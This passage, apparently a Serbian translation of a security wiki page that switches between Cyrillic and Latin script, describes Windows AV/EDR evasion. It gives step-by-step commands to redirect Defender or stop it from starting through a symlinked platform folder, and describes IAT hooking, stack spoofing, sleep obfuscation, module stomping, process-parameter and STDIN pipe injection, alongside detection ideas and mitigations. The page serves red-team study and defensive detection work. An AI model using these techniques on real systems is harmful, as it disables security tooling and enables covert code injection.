- Креирање процеса `ClipUp.exe` са необичним аргументима, нарочито ако га покрећу нестандардни покретачи, у време покретања система.
- Нове услуге конфигурисане за аутоматско покретање сумњивих бинарних датотека које се доследно покрећу пре Defender-а/антивируса. Истражите креирање/измену услуга пре неуспешног покретања Defender-а.
- Надгледање интегритета датотека Defender бинарних датотека/директоријума Platform; неочекивано креирање/измена датотека од стране процеса са заставицама заштићеног процеса.
- ETW/EDR телеметрија: потражите процесе креиране са опцијом `CREATE_PROTECTED_PROCESS` и аномалну употребу PPL нивоа од стране бинарних датотека које нису антивирусне.

Мере ублажавања
- WDAC/интегритет кода: ограничите које потписане бинарне датотеке могу да се покрећу као PPL и под којим родитељским процесима; блокирајте покретање ClipUp-а ван легитимних контекста.
- Хигијена услуга: ограничите креирање и измену услуга које се аутоматски покрећу и надгледајте манипулације редоследом покретања.
- Уверите се да су омогућене Defender-ова заштита од неовлашћених измена и заштита при раном покретању; истражите грешке при покретању које указују на оштећење бинарне датотеке.
- Размотрите онемогућавање генерисања кратких имена 8.3 на волуменима на којима се налазе безбедносни алати, ако је то компатибилно са вашим окружењем (темељно тестирајте).

## <span class="translation-source-anchor" id="neovlašćeno-menjanje-microsoft-defender-a-putem-otmice-symlink-a-fascikle-platform-version"></span><span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>Манипулација Microsoft Defender-ом отмицом симболичке везе до фасцикле верзије платформе

Windows Defender бира платформу са које ће се покренути тако што набраја подфасцикле унутар:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

Бира подфасциклу са лексикографски највишим низом верзије (нпр. `4.18.25070.5-0`), а затим одатле покреће процесе услуге Defender (уз одговарајуће ажурирање путања услуге и регистра). Овај избор се ослања на ставке директоријума, укључујући тачке за поновну обраду директоријума (симболичке везе). Администратор то може да искористи да преусмери Defender на путању у коју нападач може да уписује и тако омогући учитавање DLL-а са стране или ометање услуге.<sup>[[21]](#references)[[22]](#references)</sup>

Предуслови
- Локални администратор (потребан за креирање директоријума/симболичких веза у фасцикли Platform)
- Могућност поновног покретања рачунара или покретања поновног избора платформе Defender-а (поновно покретање услуге при покретању)
- Потребни су само уграђени алати (mklink)

Зашто функционише
- Defender блокира уписивање у сопствене фасцикле, али се при избору платформе ослања на ставке директоријума и бира лексикографски највишу верзију, а да не проверава да ли се циљ разрешава у заштићену/поуздану путању.

Корак по корак (пример)
1) Припремите уписиву копију тренутне фасцикле платформе, нпр. `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) У фасцикли Platform направите симболичку везу до директоријума са вишим бројем верзије, која упућује на вашу фасциклу:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) Покрените избор (препоручује се поновно покретање рачунара):
```cmd
shutdown /r /t 0
```
4) Проверите да ли се MsMpEng.exe (WinDefend) покреће са преусмерене путање:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
Требало би да видите путању новог процеса у оквиру `C:\TMP\AV\`, као и да конфигурација услуге/регистар одражава ту локацију.

Могућности након експлоатације
- Учитавање DLL-а са стране/извршавање кода: поставите или замените DLL-ове које Defender учитава из директоријума апликације да бисте извршили код у Defender-овим процесима. Погледајте одељак изнад: [Учитавање DLL-а са стране и проксирање](#dll-sideloading--proxying).
- Убијање/онемогућавање услуге: Уклоните симболичку везу ка верзији како конфигурисана путања при следећем покретању не би разрешавала одредиште и Defender не би могао да се покрене:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> Имајте на уму да ова техника сама по себи не омогућава ескалацију привилегија; потребна су администраторска права.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-sa-pic-om-u-stilu-crystal-kit-a"></span><span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>Закачињање API-ја/IAT-а + лажирање стека позива помоћу PIC-а (у стилу Crystal Kit-а)

Црвени тимови могу да изместе заобилажење безбедносних механизама током извршавања из C2 импланта у сам циљни модул тако што закаче његову табелу адреса увоза (IAT) и усмере изабране API-је кроз позиционо независан код (PIC) под контролом нападача. Тиме се заобилажење проширује изван малог скупа API-ја које многи комплети излажу (нпр. CreateProcessA), а исте заштите се примењују и на BOF-ове и DLL-ове за експлоатацију након компромитовања.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Приступ на високом нивоу
- Поставите PIC блок уз циљни модул помоћу рефлективног учитавача (као префикс или пратећу датотеку). PIC мора бити самосталан и позиционо независан.
- Док се DLL домаћин учитава, прођите кроз његов IMAGE_IMPORT_DESCRIPTOR и измените уносе IAT-а за циљане увозе (нпр. CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc) тако да упућују на танке PIC омотаче.
- Сваки PIC омотач извршава мере за заобилажење пре него што проследи позив правој адреси API-ја. Типичне мере обухватају:
  - Маскирање/уклањање маске меморије око позива (нпр. шифровање региона beacon-а, RWX→RX, промена назива/дозвола страница), а затим враћање у првобитно стање након позива.
  - Лажирање стека позива: направите безопасан стек и пређите у циљни API тако да анализа стека позива утврди очекиване оквире.<sup>[[9]](#references)</sup>
- Ради компатибилности, извезите интерфејс како би Aggressor скрипта (или еквивалент) могла да региструје API-је за закачињање у Beacon-у, BOF-овима и DLL-овима за експлоатацију након компромитовања.

Зашто овде користити закачињање IAT-а
- Ради за сваки код који користи закачени увоз, без измене кода алата и без ослањања на то да Beacon посредује у позивању одређених API-ја.
- Обухвата и DLL-ове за експлоатацију након компромитовања: закачињање LoadLibrary* омогућава пресретање учитавања модула (нпр. System.Management.Automation.dll, clr.dll) и примену истог маскирања/заобилажења стека на њихове API позиве.
- Враћа поуздано коришћење команди за накнадну експлоатацију које покрећу процесе, упркос детекцијама заснованим на стеку позива, тако што обавија CreateProcessA/W.

Скица минималног закачињања IAT-а (псеудокод за x64 C/C++)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Napomene
- Примените закрпу након релокација/ASLR-а, а пре прве употребе увоза. Рефлективни учитавачи као што су TitanLdr/AceLdr показују закачињање током DllMain-а учитаног модула.
- Омотачи нека буду мали и безбедни за PIC; прави API разрешите помоћу првобитне вредности IAT-а коју сте сачували пре закрпљивања или помоћу LdrGetProcedureAddress.
- Користите прелазе RW → RX за PIC и избегавајте да странице остану уписиве и извршиве.

Омотач за лажирање стека позива
- PIC омотачи у стилу Draugr-а праве лажни ланац позива (повратне адресе у безопасним модулима), а затим преусмеравају извршавање у прави API.
- Тиме се заобилазе детекције које од Beacon-а/BOF-ова очекују канонске стекове при позивању осетљивих API-ја.
- Kombinujte sa tehnikama sečenja steka/slaganja steka kako biste dospeli u očekivane okvire pre API prologa.

Operativna integracija
- Dodajte reflektivni učitavač na početak DLL-ova sa post-eksploatacionim kodom kako bi se PIC i hook-ovi automatski inicijalizovali pri učitavanju DLL-a.
- Koristite Aggressor skriptu za registrovanje ciljnih API-ja, tako da Beacon i BOF-ovi transparentno koriste isti put za izbegavanje detekcije, bez izmena koda.

Razmatranja u vezi sa detekcijom/DFIR-om
- Integritet IAT-a: stavke koje ukazuju na adrese koje nisu deo slike (hipa/anonimne); periodična provera pokazivača na uvezene funkcije.
- Anomalije steka: povratne adrese koje ne pripadaju učitanim slikama; nagli prelazi na PIC koji nije deo slike; nedosledno poreklo u lancu poziva RtlUserThreadStart.
- Telemetrija učitavača: upisi u IAT unutar procesa, aktivnost DllMain-a u ranoj fazi koja menja uvezene trampoline, neočekivane RX oblasti nastale pri učitavanju.
- Izbegavanje učitavanja slika: ako se presreće LoadLibrary*, nadgledajte sumnjiva učitavanja automatizacionih/CLR sklopova povezana sa događajima maskiranja memorije.

Povezani gradivni elementi i primeri
- Reflektivni učitavači koji obavljaju izmenu IAT-a tokom učitavanja (npr. TitanLdr, AceLdr)
- Hook-ovi za maskiranje memorije (npr. simplehook) i PIC sa sečenjem steka (stackcutting)
- PIC stubovi za lažiranje steka poziva (npr. Draugr)


## <span class="translation-source-anchor" id="iat-hooking-pri-učitavanju--sleep-obfuscation-crystal-palacepico"></span><span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>IAT hook-ovi u trenutku uvoza + obfuskacija spavanja (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="iat-hooks-pri-učitavanju-preko-rezidentnog-pico-a"></span><span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>IAT hook-ovi u trenutku uvoza preko rezidentnog PICO-a

Ako kontrolišete reflektivni učitavač, možete postaviti hook-ove na uvoze **tokom** `ProcessImports()`, tako što ćete pokazivač učitavača na `GetProcAddress` zameniti prilagođenim razrešivačem koji najpre proverava hook-ove:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Napravite **rezidentni PICO** (trajni PIC objekat) koji opstaje nakon što se privremeni PIC učitavača sam oslobodi.
- Izvezite funkciju `setup_hooks()` koja prepisuje razrešivač uvoza učitavača (npr. `funcs.GetProcAddress = _GetProcAddress`).
- U funkciji `_GetProcAddress` preskočite uvoze po ordinalu i koristite pretragu hook-ova zasnovanu na hešu, kao što je `__resolve_hook(ror13hash(name))`. Ako hook postoji, vratite ga; u suprotnom pozovite pravi `GetProcAddress`.
- Registrujte ciljeve hook-ova u vreme povezivanja pomoću unosa Crystal Palace-a `addhook "MODULE$Func" "hook"`. Hook ostaje važeći jer se nalazi unutar rezidentnog PICO-a.

Time se postiže **preusmeravanje IAT-a u trenutku uvoza** bez izmene odeljka koda učitanog DLL-a nakon učitavanja.

### <span class="translation-source-anchor" id="forsiranje-hookable-import-a-kada-cilj-koristi-peb-walking"></span><span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Forsiranje uvoza koji podržavaju hook-ove kada cilj koristi obilazak PEB-a

Hook-ovi postavljeni u trenutku uvoza aktiviraju se samo ako se funkcija zaista nalazi u IAT-u cilja. Ako modul razrešava API-je obilaskom PEB-a i heširanjem (bez unosa u tabeli uvoza), forsirajte stvarni uvoz kako bi ga obradio put učitavača `ProcessImports()`:

- Zamenite razrešavanje izvezenih simbola pomoću heša (npr. `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) direktnom referencom, kao što je `&WaitForSingleObject`.
- Kompajler emituje IAT unos, što omogućava presretanje kada reflektivni učitavač razrešava uvoze.

### <span class="translation-source-anchor" id="sleepidle-obfuscation-u-ekko-stilu-bez-patchovanja-sleep"></span><span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>Obfuskacija spavanja/neaktivnosti u Ekko stilu bez zakrpljivanja `Sleep()`

Umesto zakrpljivanja funkcije `Sleep`, zakačite **stvarne primitive čekanja/IPC-a** koje implant koristi (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). Za duga čekanja, obavijte poziv obfuskacionim lancem u Ekko stilu koji tokom neaktivnosti šifruje sliku u memoriji:<sup>[[31]](#references)[[27]](#references)</sup>

- Koristite `CreateTimerQueueTimer` da zakažete niz povratnih poziva koji pozivaju `NtContinue` sa pripremljenim `CONTEXT` okvirima.
- Tipičan lanac (x64): postavite sliku na `PAGE_READWRITE` → šifrujte RC4 algoritmom pomoću `advapi32!SystemFunction032` preko cele mapirane slike → obavite blokirajuće čekanje → dešifrujte RC4 algoritmom → **vratite dozvole za svaki odeljak** prolaskom kroz PE odeljke → signalizirajte završetak.
- `RtlCaptureContext` daje predložak `CONTEXT`; klonirajte ga u više okvira i podesite registre (`Rip/Rcx/Rdx/R8/R9`) da biste pozvali svaki korak.

Operativni detalj: za duga čekanja vratite „uspeh“ (npr. `WAIT_OBJECT_0`) kako bi pozivalac nastavio dok je slika maskirana. Ovaj obrazac skriva modul od skenera tokom perioda neaktivnosti i izbegava klasični potpis „zakrpljenog `Sleep()`“.

Ideje za detekciju (zasnovane na telemetriji)
- Nalet povratnih poziva funkcije `CreateTimerQueueTimer` koji upućuju na `NtContinue`.
- Upotreba funkcije `advapi32!SystemFunction032` nad velikim, neprekinutim baferima veličine slike.
- Zaštita velikog opsega pomoću `VirtualProtect`, praćena prilagođenim vraćanjem dozvola za svaki odeljak.

### <span class="translation-source-anchor" id="runtime-cfg-registracija-za-sleep-obfuscation-gadget-e"></span><span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>Registracija CFG-a tokom izvršavanja za gedžete za obfuskaciju spavanja

Na ciljnim sistemima sa omogućenim CFG-om, prvi indirektni skok u gedžet unutar funkcije, poput `jmp [rbx]` ili `jmp rdi`, obično će srušiti proces sa statusom `STATUS_STACK_BUFFER_OVERRUN` jer gedžet nije prisutan u CFG metapodacima modula. Da bi lanci u Ekko/Kraken stilu funkcionisali u ojačanim procesima:<sup>[[30]](#references)</sup>

- Registrujte svako indirektno odredište koje lanac koristi pomoću unosa `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` i `CFG_CALL_TARGET_VALID`.
- Za adrese unutar učitanih slika (`ntdll`, `kernel32`, `advapi32`), `MEMORY_RANGE_ENTRY` mora da počinje na **bazi slike** i da obuhvata **punu veličinu slike**.
- Za ručno mapirane/PIC/stomped regione, umesto toga koristite **bazu alokacije** i veličinu alokacije.
- Označite ne samo gedžet za dispečiranje već i izvezene funkcije do kojih se dolazi indirektno (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, sistemske pozive za čekanje/događaje), kao i sve izvršne odeljke pod kontrolom napadača koji će postati indirektna odredišta.

Time se lanci spavanja u stilu ROP/JOP pretvaraju iz „rade samo u procesima bez CFG-a“ u ponovo upotrebljiv primitiv za `explorer.exe`, pregledače, `svchost.exe` i druge krajnje tačke kompajlirane sa opcijom `/guard:cf`.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-za-uspavane-thread-ove"></span><span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>Bezbedno lažiranje steka za niti koje miruju

Potpuna zamena `CONTEXT` strukture je upadljiva i može da izazove probleme na sistemima sa CET Shadow Stack-om jer lažirani `Rip` i dalje mora da se podudara sa hardverskim senkovitim stekom. Bezbedniji obrazac za maskiranje spavanja je:<sup>[[30]](#references)</sup>

- Izaberite drugu nit u istom procesu i pročitajte granice njenog steka u `NT_TIB` / TEB-u (`StackBase`, `StackLimit`) pomoću funkcije `NtQueryInformationThread`.
- Napravite rezervnu kopiju stvarnog TEB/TIB-a trenutne niti.
- Uhvatite stvarni kontekst spavanja pomoću funkcije `GetThreadContext`.
- Kopirajte **samo** stvarni `Rip` u lažni kontekst, ostavljajući lažni `Rsp`/stanje steka netaknutim.
- Tokom perioda spavanja kopirajte `NT_TIB` lažne niti u trenutni TEB, kako bi razmotavači steka ostali unutar legitimnog opsega steka.
- Po završetku čekanja vratite originalni TIB i kontekst niti.

Time se čuva pokazivač instrukcije usklađen sa CET-om, a istovremeno se obmanjuju razmotavači steka u EDR-u koji veruju metapodacima steka u TEB-u pri proveri razmotavanja.

### <span class="translation-source-anchor" id="apc-based-alternativa-kraken-mask"></span><span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>Alternativa zasnovana na APC-ovima: Kraken Mask

Ako je dispečovanje preko reda tajmera previše prepoznatljivo po potpisu, isti niz radnji spavanja, šifrovanja, lažiranja i vraćanja može se izvršiti iz suspendovane pomoćne niti pomoću redova APC-ova:<sup>[[27]](#references)</sup>

- Napravite pomoćnu nit sa `NtTestAlert` kao ulaznom tačkom.
- Stavite pripremljene `CONTEXT` okvire/APC-ove u red pomoću `NtQueueApcThread` i obradite ih pomoću `NtAlertResumeThread`.
- Čuvajte stanje lanca na hipu umesto na steku pomoćne niti, kako biste izbegli iscrpljivanje podrazumevanog steka niti od 64 KB.
- Koristite `NtSignalAndWaitForSingleObject` da biste atomski signalizirali početni događaj i blokirali se.
- Suspendujte glavnu nit pre vraćanja TIB-a/konteksta (`NtSuspendThread` → vraćanje → `NtResumeThread`) da biste skratili vremenski prozor trke u kojem bi skener mogao da zatekne delimično vraćen stek.

Ovim se potpis `CreateTimerQueueTimer` + `NtContinue` zamenjuje potpisom pomoćne niti/APC-a, uz zadržavanje istih ciljeva: maskiranja pomoću RC4 i lažiranja steka.

Dodatne ideje za detekciju
- `NtSetInformationVirtualMemory` sa `VmCfgCallTargetInformation` neposredno pre spavanja, čekanja ili dispečovanja APC-a.
- `GetThreadContext`/`SetThreadContext` obuhvaćeni pozivom `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` ili `ConnectNamedPipe`.
- Poziv `NtQueryInformationThread`, a zatim direktni upisi u granice steka TEB-a/TIB-a trenutne niti.
- Lanci `NtQueueApcThread`/`NtAlertResumeThread` koji posredno dolaze do funkcija `SystemFunction032`, `VirtualProtect` ili pomoćnih funkcija za vraćanje dozvola sekcije.
- Ponovljena upotreba kratkih potpisa gadžeta, kao što su `FF 23` (`jmp [rbx]`) ili `FF E7` (`jmp rdi`), kao tačaka za preusmeravanje izvršavanja unutar potpisanih modula.


## <span class="translation-source-anchor" id="precizno-module-stomping"></span><span class="translation-source-anchor" id="precision-module-stomping"></span>Precizno prepisivanje modula

Prepisivanjem modula izvršavaju se korisni tereti iz odeljka **`.text` DLL-a koji je već mapiran unutar ciljnog procesa** , umesto da se dodeljuje očigledna privatna izvršna memorija ili učitava novi potrošni DLL. Cilj prepisivanja treba da bude **učitana slika potkrepljena datotekom na disku** , čiji prostor za kod može da primi korisni teret bez oštećivanja putanja koda koje su procesu i dalje potrebne.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Pouzdan izbor cilja

Naivno prepisivanje uobičajenih modula kao što su `uxtheme.dll` ili `comctl32.dll` nepouzdano je: DLL možda nije učitan u udaljeni proces, a premala oblast koda može dovesti do pada procesa. Pouzdaniji postupak je:

1. Nabrojte module ciljnog procesa i napravite **spisak za uključivanje samo sa nazivima** već učitanih DLL-ova.
2. Najpre napravite payload i zabeležite njegovu **tačnu veličinu u bajtovima**.
3. Skenirajte DLL-ove na disku koji dolaze u obzir i uporedite **`.text` `Misc_VirtualSize`** PE sekcije sa veličinom payload-a. Ovo je važnije od veličine datoteke jer odražava veličinu izvršne sekcije **kada se mapira u memoriju**.
4. Parsирајте **tabelu adresa izvoza (EAT)** i odaberite RVA izvezene funkcije kao početni pomeraj za prepisivanje.
5. Izračunajte **poluprečnik posledica**: ako je payload veći od granice izabrane funkcije, prepisаće susedne izvoze koji se u memoriji nalaze iza nje.

Tipični pomoćni alati za izviđanje i izbor koji se koriste u praksi:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Operativne napomene
- Dajte prednost DLL-ovima koji su **već učitani** u udaljenom procesu da biste izbegli telemetriju koju stvaraju `LoadLibrary` i neočekivano učitavanje slike.
- Dajte prednost izvezenim funkcijama koje ciljna aplikacija retko izvršava; u suprotnom, uobičajeni tokovi izvršavanja mogu naići na prepisane bajtove pre ili posle kreiranja niti.
- Za velike implantate često je potrebno promeniti način ugrađivanja shellcode-a iz string literala u **inicijalizator niza bajtova/u vitičastim zagradama** kako bi ceo bafer bio ispravno predstavljen u izvornom kodu injektora.

Ideje za otkrivanje
- Udaljeni upisi u **izvršne stranice potkrepljene slikom** (`MEM_IMAGE`, `PAGE_EXECUTE*`) umesto u češće privatne RWX/RX alokacije.
- Ulazne tačke izvoza čiji se bajtovi u memoriji više ne podudaraju sa odgovarajućom datotekom na disku.
- Udaljene niti ili preusmeravanja konteksta koje započinju izvršavanje unutar izvoza legitimnog DLL-a čiji su početni bajtovi nedavno izmenjeni.
- Sumnjivi nizovi poziva `VirtualProtect(Ex)` / `WriteProcessMemory` nad stranicama `.text` DLL-a, nakon kojih sledi kreiranje niti.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>Trovanje parametara procesa (P3)

Trovanje parametara procesa (P3) je tehnika **ubacivanja u proces / izbegavanja EDR-a** koja zaobilazi klasični put udaljenog upisa (`VirtualAllocEx` + `WriteProcessMemory`). Umesto kopiranja bajtova u već pokrenuti ciljni proces, zloupotrebljava činjenicu da Windows **kopira odabrane parametre za pokretanje funkcije `CreateProcessW` u podređeni proces** i smešta ih unutar `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="prenosnici-koji-mogu-biti-zatrovani-i-koje-kopira-createprocessw"></span><span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>Prenosioci podložni trovanju koje kopira `CreateProcessW`

Korisni prenosioci su:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (uz `CREATE_UNICODE_ENVIRONMENT`) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Praktična ograničenja prenosilaca:

- `lpCommandLine` mora pokazivati na **memoriju u koju može da se upisuje** za `CreateProcessW` i ograničen je na **32.767 Unicode znakova** , uključujući završni null znak.
- `lpEnvironment` mora biti Unicode blok okruženja sastavljen od uzastopnih nizova `NAME=VALUE\0`, završen dodatnim `\0`.
- `lpReserved` је званично резервисан, па мапирање `ShellInfo` треба сматрати детаљем имплементације, а не стабилним документованим уговором.

Ово претвара уобичајено креирање процеса у **примитив за пренос корисног терета**. Оператер креира подређени процес са почетним подацима под контролом нападача и препушта Windows-у да изврши копирање између процеса.

### <span class="translation-source-anchor" id="tok-udaljenog-pronalaženja-bez-udaljenih-api-ja-za-upis"></span><span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Ток удаљеног проналажења без API-ја за удаљено уписивање

Након креирања подређеног процеса, пронађите копирани бафер помоћу **примитива само за читање** :

1. `NtQueryInformationProcess(ProcessBasicInformation)` → преузмите `PROCESS_BASIC_INFORMATION.PebBaseAddress`
2. Прочитајте удаљени `PEB`
3. Пратите `PEB.ProcessParameters`
4. Прочитајте `RTL_USER_PROCESS_PARAMETERS`
5. Употребите изабрани показивач:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

Минимални ток:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="izvršavanje-kopiranog-bafera-parametara"></span><span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Извршавање копираног бафера параметара

Копирани регион параметара је обично `RW`, а не извршив. Уобичајени ланац P3 је:

1. Креирајте процес на уобичајен начин (не у суспендованом стању)
2. Означите изабрану страницу параметара као извршиву помоћу `NtProtectVirtualMemory` / `VirtualProtectEx`
3. Поново употребите ручицу главне нити која је већ враћена у `PROCESS_INFORMATION`
4. Преусмерите извршавање помоћу `NtSetContextThread` (`CONTEXT_CONTROL`, препишите `RIP`)

За разлику од класичних токова отимања нити, ово **не захтева** `SuspendThread` / `ResumeThread`; контекст се може променити директно преко враћене ручице главне нити.

Тако се избегава неколико API-ја који се често надзиру због убацивања кода:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- често и `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="ograničenje-nul-bajta-i-etapni-shellcode"></span><span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Ограничење нултог бајта и фазни шел-код

Сва три носача су **стринг или подаци слични стрингу**, па се сирови корисни терет који садржи `0x00` одсеца током преноса. Практично заобилазно решење је **прва фаза без нултих бајтова** која реконструише константе током извршавања, а затим учитава произвољну другу фазу.

Једноставан образац је синтеза константи заснована на XOR-у:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

Тако прва фаза може да направи стрингове на стеку, аргументе API-ја, путање DLL-ова или учитавач шел-кода друге фазе, а да у пренетом параметру не уграђује нулте бајтове.

### <span class="translation-source-anchor" id="api-pozivi-zasnovani-na-steku-iz-prvog-stepena"></span><span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>Позиви API-ја засновани на стеку из прве фазе

Када прва фаза мора да позива API-је као што је `LoadLibraryA`, може да:

- постави стринг/бафер на стек циљног процеса
- резервише **32 бајта x64 shadow простора**
- постави `RCX`, `RDX`, `R8`, `R9` на константе или показиваче релативне у односу на `RSP`
- одржи `RSP` **поравнатим на 16 бајтова** пре позива

Друга фаза затим може да се копира са стека у област додељену са `PAGE_READWRITE`, да јој се помоћу `VirtualProtect` промени заштита у `PAGE_EXECUTE_READ` и да се скочи на њу, чиме се избегава директна додела RWX меморије.

### <span class="translation-source-anchor" id="ideje-za-detekciju"></span><span class="translation-source-anchor" id="detection-ideas"></span>Идеје за откривање

Добре могућности за лов на претње које су аутори навели:

- `VirtualProtectEx` / `NtProtectVirtualMemory` који чине **странице параметара процеса извршним**
- промена те заштите, након које следи `SetThreadContext` / `NtSetContextThread`
- удаљено читање `PEB`, а затим `RTL_USER_PROCESS_PARAMETERS`
- неуобичајено дуге вредности / вредности велике ентропије за `lpCommandLine`, `lpEnvironment` или `STARTUPINFO.lpReserved` током креирања процеса

### <span class="translation-source-anchor" id="notes"></span>Napomene

- P3 је **трик за пренос између процеса**, а не самостална потпуна примитива за извршавање: копираном параметру је и даље потребно променити дозволе за извршавање и применити метод за преусмеравање извршавања.
- Аутори су разматрали `RtlCreateProcessReflection` / Dirty Vanity, али су га одбацили јер интерно долази до сумњивих примитива као што су `NtWriteVirtualMemory` и `NtCreateThreadEx`.

За испоруку корисног терета у **постојећи** Windows процес путем описа нити, а затим отмицу повратне адресе нити која чека, погледајте [Thread Name-Calling and Waiting Thread Hijacking](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Убацивање преко цеви конзолног STDIN-а

Интерактивни конзолни подређени процес такође може да послужи као **примитива за пренос корисног терета**. Убацивач преусмерава стандардни улаз подређеног процеса на цев и шаље маркер, а затим шел-код. Након што конзолни програм прочита податке у сопствену приватну меморију, убацивач проналази тај бафер, омогућава његово извршавање и преусмерава нит подређеног процеса на њега. Тиме се избегавају `VirtualAllocEx` и `WriteProcessMemory`, али ово је и даље убацивање у процес, а не општи начин за заобилажење EDR-а.<sup>[[41]](#references)</sup>

Упркос опису „именованом цеви“, референтна имплементација позива `CreatePipe`, који прави **анонимну цев**. Windows интерно имплементира анонимне цеви помоћу јединствено именованих објеката цеви, али PoC нити бира путању `\\.\pipe\<name>` нити позива `CreateNamedPipe`. Прави наследиве ручке са подразумеваним безбедносним дескриптором, поставља ручку за читање у `STARTUPINFO.hStdInput`, поставља `STARTF_USESTDHANDLES` и покреће нови подређени процес са омогућеним наслеђивањем ручки. Stoga ovaj PoC pokreće dostavljeni izvršni fajl konzole; ne povezuje njegov cevovod sa postojećim procesom.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="referentni-tok-rada"></span><span class="translation-source-anchor" id="reference-workflow"></span>Referentni postupak

Implementacija koristi sledeći niz koraka:<sup>[[41]](#references)</sup>

1. Kreirajte parove anonimnih cevovoda za detetov `STDIN` i `STDOUT`. Uklonite nasleđivanje sa dva rukovaoca na strani roditelja i zatvorite duplikate rukovalaca na strani deteta u roditelju nakon kreiranja procesa.
2. Pokrenite interaktivni izvršni fajl, kao što je `netsh.exe` ili `nslookup.exe`, sa opcijom `CREATE_NEW_CONSOLE`. Dete nasleđuje preusmerene standardne rukovaoce.
3. Pošaljite ceo binarni niz `rawData` pomoću funkcije `WriteFile` kroz rukovalac `STDIN` na strani roditelja. Konzolni program obrađuje bajtove i ostavlja kopiju u jednom od svojih privatnih dodeljenih regiona.
4. Prođite kroz adresni prostor deteta pomoću funkcije `VirtualQueryEx`, pročitajte kandidate za regione `MEM_PRIVATE` pomoću funkcije `ReadProcessMemory` i potražite marker na početku niza `rawData`.
5. Promenite otkriveni bafer u `PAGE_EXECUTE_READWRITE` pomoću funkcije `VirtualProtectEx`.
6. Pronađite glavnu nit, suspendujte je, postavite `RIP` na `found_address + 0x19` pomoću funkcije `NtSetContextThread`, pa je nastavite.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

